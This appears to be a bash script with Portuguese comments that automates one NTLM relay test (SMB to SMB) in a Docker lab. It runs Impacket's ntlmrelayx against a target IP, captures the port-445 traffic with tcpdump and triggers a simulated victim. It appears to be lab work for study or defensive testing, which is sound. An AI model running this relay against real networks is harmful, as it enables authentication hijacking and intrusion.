#!/bin/bash
# Roda UM teste de relay SMB->SMB: alvo unico, uma vitima, um pcap.
# Uso: relay_probe.sh <IP_ALVO> <NOME_DO_TESTE>
set -u
ALVO="$1"; NOME="$2"
docker exec relay pkill -f ntlmrelayx.py 2>/dev/null; docker exec relay pkill -f "sleep 86400" 2>/dev/null; docker exec relay pkill tcpdump 2>/dev/null; sleep 1
docker exec -d relay sh -c "tcpdump -i eth0 -U -w /tmp/relay_${NOME}.pcap 'tcp port 445' > /tmp/tcpdump_${NOME}.log 2>&1"
# stdin PRECISA ficar aberto: ntlmrelayx 0.13 faz sys.stdin.read() e sai com rc=0
# na hora se o stdin for EOF (docker exec sem -t, nohup com /dev/null). O sleep
# segura a ponta de escrita do pipe para o read() bloquear.
docker exec -d relay sh -c "sleep 86400 | ntlmrelayx.py -t smb://${ALVO} -smb2support --no-dump --no-da --no-acl > /tmp/ntlmrelayx_${NOME}.log 2>&1"
sleep 4
echo "=== VITIMA -> relay (alvo ${ALVO}) ==="
timeout 25 docker exec victim python3 /tmp/relay_victim.py 172.28.77.99 2>&1 | tail -5
sleep 5
docker exec relay pkill -f ntlmrelayx.py 2>/dev/null; docker exec relay pkill tcpdump 2>/dev/null; sleep 1
echo "=== LOG NTLMRELAYX ==="
docker exec relay sed -n '/Servers started/,$p' /tmp/ntlmrelayx_${NOME}.log
